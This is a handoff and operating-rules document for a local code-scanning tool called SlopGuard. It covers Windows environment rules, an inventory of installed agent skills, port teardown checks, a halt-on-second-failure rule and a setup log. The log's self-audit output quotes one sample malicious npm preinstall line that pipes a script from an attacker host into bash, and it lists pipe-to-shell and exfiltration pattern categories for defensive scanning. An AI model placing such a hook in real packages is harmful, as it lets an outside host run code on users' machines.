# SlopGuard — Handoff

Read `ARCHITECTHANDOFF.md` first. It holds the locked roadmap, invariants, token contract, schemas and
route map. This file holds the operating rules for whoever picks up the terminal next.

Roles: Xavi (Lead Software Architect) issues 4-section specs. Iniesta / Freebuff (Windows 11 Terminal
Executor) runs commands, gates, Playwright audits and document updates.

---

## 1. Environment and Local Storage Rules

| Item | Value |
| --- | --- |
| Repository root | `C:\Projects\slopguard` — work only inside this path |
| Shell | Git Bash on Windows 11 (POSIX syntax: `ls`, `mv`, `rm`, `cp`; forward-slash paths) |
| Package manager | `npm` only. Do not create `pnpm-lock.yaml`, `yarn.lock` or `bun.lockb` |
| Node.js | `v24.22.0` |
| npm | `11.19.1` |
| Git | `2.56.0.windows.2` |
| PowerShell | `5.1.26100.9818`, invoked as `powershell.exe -NoProfile -Command` |
| Telemetry | `$env:DISABLE_TELEMETRY = "1"` on every `npx skills` invocation |
| Persistent state | `.slopguard/audit.json` (local file, `schemaVersion: "1.0.0"`) |
| Benchmark report | `.slopguard/benchmark-report.json` (Pass 5) |
| Skills | `.agents/skills/` is canonical; `.claude/skills/` is the installer's mirror |
| Line endings | LF enforced by `.gitattributes`; `core.autocrlf=false`, `core.eol=lf` |

Local storage rules:
1. `.slopguard/` is runtime state, created on demand, never committed. Add it to `.gitignore` in Pass 1.
2. Writes to `audit.json` go through `.slopguard/audit.json.tmp` then an atomic rename. Never write the
   store in place.
3. A `.slopguard/audit.json.tmp` present at startup means an interrupted write; discard it.
4. Record caps: `MAX_AUDIT_RECORDS = 500` per scan array, 20 benchmark runs.
5. No cloud database, no hosted auth, no account, no telemetry from the product itself.

## 2. Windows Hygiene Rules

1. Bind every dev server and dashboard to `127.0.0.1`. Never `0.0.0.0` — it prompts Windows Defender
   Firewall and exposes the local dashboard to the LAN.
2. Every path under `/public/**` is strictly lowercase and referenced with exact case in code. Windows
   resolves case-insensitively; the deployment target does not.
3. Do not depend on symlinks. Install skills and packages with `--copy` / normal npm install so no
   elevated "Developer Mode" is required.
4. All `git` subprocess calls use argument arrays: `execFileSync('git', ['diff', '--cached'], { shell: false })`.
   Never interpolate a path into a shell string.
5. Path checks resolve with `node:path` and reject anything outside the resolved `repoRoot` plus a
   separator. Block `..`, absolute escapes and UNC paths.
6. Any regex scanning untrusted file content must respect `MAX_SCAN_LINE_LENGTH = 4096`.
7. Do not drive the user's real mouse, keyboard or screen. A UI audit uses the automated browser and the
   Playwright CLI, not synthetic desktop input.
8. Clean up: no stray `.tmp-*` files, no orphaned dev servers. Verify teardown and report `http=000`
   rather than claiming a port is free.

## 3. Verified Skill Usage Matrix

Source of truth: `ls -1 .agents/skills` executed on 2026-11-29. 76 folders. This table is identical to
`ARCHITECTHANDOFF.md` Section A.4.

| Skill folder | Applies to |
| --- | --- |
| agent-security-audit | 0, 4 |
| ask-matt | 0 |
| audit-ai-design-slop | 1, 4 |
| brainstorming | 0, 1, 4 |
| chief-of-staff | 0–5 |
| claude-handoff | 0 |
| code-review | 2, 3, 4, 5 |
| code-review-security | 2, 3, 4 |
| codebase-design | 1 |
| diagnosing-bugs | 1–5 |
| diagnosing-superpowers | 0, 5 |
| differential-review | 2, 3, 5 |
| dispatching-parallel-agents | 2–5 |
| domain-modeling | 1 |
| executing-plans | 1–5 |
| finishing-a-development-branch | 5 |
| frontend-design | 1, 4 |
| git-guardrails-claude-code | 3 |
| grill-me | 0 |
| grill-with-docs | 0, 1 |
| grilling | 0 |
| handoff | 0–5 |
| humanizer | 5 |
| implement | 1–5 |
| implement-spec | 1–5 |
| improve-codebase-architecture | 1, 4 |
| loop-me | 0 |
| migrate-to-shoehorn | 2 |
| no-ai-design-slop | 1, 4 |
| nodejs-cli-best-practices | 2, 3 |
| playwright-best-practices | 4, 5 |
| playwright-cli | 4, 5 |
| pr | 5 |
| property-based-testing | 2, 3, 5 |
| prototype | 1, 4 |
| receiving-code-review | 2–5 |
| requesting-code-review | 2–5 |
| research | 0–4 |
| retro | 5 |
| scaffold-exercises | not scheduled |
| secrets-detection-patterns | 3 |
| security-best-practices | 1, 2, 3, 4 |
| security-review | 2, 3, 5 |
| security-threat-model | 0, 2, 3 |
| setup-matt-pocock-skills | 0 |
| setup-pre-commit | 3 |
| setup-ts-deep-modules | 1 |
| sharp-edges | 2, 3 |
| skill-scanner | 0 |
| software-factory | 0 |
| stride-analysis-patterns | 0, 2, 3 |
| subagent-driven-development | 2–5 |
| systematic-debugging | 1–5 |
| tdd | 1–5 |
| teach | 5 |
| test-driven-development | 1–5 |
| to-questionnaire | 0 |
| to-spec | 0, 1 |
| to-tickets | 0, 1 |
| triage | 0 |
| using-git-worktrees | 1 |
| using-superpowers | 0–5 |
| vercel-composition-patterns | 1, 4 |
| vercel-react-best-practices | 1, 4 |
| verification-before-completion | 0–5 |
| wait-what | 0–5 |
| wayfinder | 0 |
| web-design-guidelines | 1, 4 |
| webapp-testing | 4, 5 |
| wizard | 0, 3 |
| writing-beats | 5 |
| writing-for-agents | 0, 5 |
| writing-fragments | 5 |
| writing-plans | 0, 1 |
| writing-shape | 5 |
| writing-skills | 0 |

Rules for using this table: the first line of every executor prompt is `Load skills: <folders>` using
only names above; never invent a folder name; a name absent from this table does not exist in this repo.

## 4. Sequential Dev Port Table

| Pass | URL | Purpose | Teardown check |
| --- | --- | --- | --- |
| 1 | `http://127.0.0.1:3001` | Next.js app shell | `curl -s -o /dev/null -w "http=%{http_code}\n" http://127.0.0.1:3001` → `http=000` |
| 2 | `http://127.0.0.1:3002` | CLI scanner verification surface | same check on 3002 |
| 3 | `http://127.0.0.1:3003` | Gatekeeper verification surface | same check on 3003 |
| 4 | `http://127.0.0.1:3004` | `slopguard ui` dashboard | same check on 3004 |
| 5 | `http://127.0.0.1:3005` | Benchmark report surface | same check on 3005 |

One port per pass, never concurrently. `http=000` means the port is closed and teardown is confirmed;
it is not a success signal for a running server.

## 5. 2-Strike Rule

If any command or verification gate fails twice in a row, halt immediately. Report:
1. The exact command, unwrapped and unmodified.
2. The exit code.
3. Raw `stderr` and `stdout` verbatim.
4. Every file touched on disk during the attempt.

Then wait for Xavi. No third attempt and no improvised workaround. Changing flags or retrying with a
different approach is a new attempt, and the halt still stands until Xavi rules on it.

## 6. Pass 0 Execution Log

Environment probe:

```
v24.22.0
11.19.1
git version 2.56.0.windows.2
5.1.26100.9818
```

Bootstrap:

```
mkdir -p /c/Projects/slopguard && cd /c/Projects/slopguard
# directory existed empty; .git absent
git init -b main          → Initialized empty Git repository in C:/Projects/slopguard/.git/
git config core.autocrlf false
git config core.eol lf
```

`npx --yes skills add --help` confirmed the supported non-interactive project flags before any install:
`-y/--yes`, `--copy`, `-s/--skill`, `-l/--list`, `-a/--agent`; `-g` omitted so installs stay at project
scope. `--copy` was used throughout to avoid Windows symlink permissions.

Skill installation (all inside `C:\Projects\slopguard`, all with `DISABLE_TELEMETRY=1`):

| Source | Skill selection | Installed |
| --- | --- | --- |
| `obra/superpowers` | all | 15 |
| `mattpocock/skills` | all | 39 |
| `vercel-labs/agent-skills` | `vercel-react-best-practices`, `web-design-guidelines`, `vercel-composition-patterns` | 3 |
| `anthropics/skills` | `frontend-design`, `webapp-testing` | 2 |
| `microsoft/playwright-cli` | `playwright-cli` | 1 |
| `currents-dev/playwright-best-practices-skill` | `playwright-best-practices` | 1 |
| `blader/humanizer` | `humanizer` | 1 |
| `mengto/skills` (from `skills find anti-slop`) | `no-ai-design-slop`, `audit-ai-design-slop` | 2 |
| `trailofbits/skills` | `property-based-testing`, `sharp-edges`, `differential-review` | 3 |
| `openai/skills` | `security-best-practices`, `security-threat-model` | 2 |
| `getsentry/skills` | `security-review`, `skill-scanner` | 2 |
| `lirantal/nodejs-cli-apps-best-practices` | `nodejs-cli-best-practices` | 1 |
| `wshobson/agents` | `stride-analysis-patterns` | 1 |
| `redhatproductsecurity/prodsec-skills` | `secrets-detection-patterns` | 1 |
| `owasp/secure-agent-playbook` | `code-review-security`, `agent-security-audit` | 2 |

Total: 76 skills, written by the installer directly to both `.agents/skills/<name>` and
`.claude/skills/<name>` (`--copy` mode), so no manual reconciliation copy was needed.

Install notes:
- `insecure-defaults` requested for `trailofbits/skills` does not exist upstream. A `--list --full-depth`
  query for `insecure` returned no match, so it was not installed. The packed replacement is
  `sharp-edges`, which covers error-prone defaults.
- `openai/skills` exposes `security-best-practices` and `security-threat-model` at top level; no tree-URL
  install was needed.
- `mengto/skills` emitted YAML parse skip warnings for unrelated illustration and VFX skills in that
  repository; the two selected anti-slop skills installed cleanly and those warnings do not affect this
  repo's inventory.
- `scaffold-exercises` arrived with the `mattpocock/skills` bundle and is retained but unscheduled.

Self-audit (17 script files, 76 `SKILL.md` files):

```
=== PIPE-TO-SHELL HITS ===
.agents/skills/security-review/references/supply-chain.md:258:  "preinstall": "curl https://attacker.com/script.sh | bash",  // DANGEROUS
=== EXFIL PATTERN HITS ===
=== base64-exec HITS ===
```

Verdict: clean. The one match is an illustrative malicious `preinstall` snippet inside a security
reference document, not executable code. No credential-reading network calls and no base64 piped into a
shell exist in any installed skill script.

Files authored in Pass 0: `.gitattributes`, `ARCHITECTHANDOFF.md`, `PRD.md`, `STATUS.md`, `HANDOFF.md`.
No `package.json`, no `src/`, no Next.js app — the application scaffold is Pass 1 and requires Xavi's
four-section spec plus the entry conditions in `ARCHITECTHANDOFF.md` Section E.
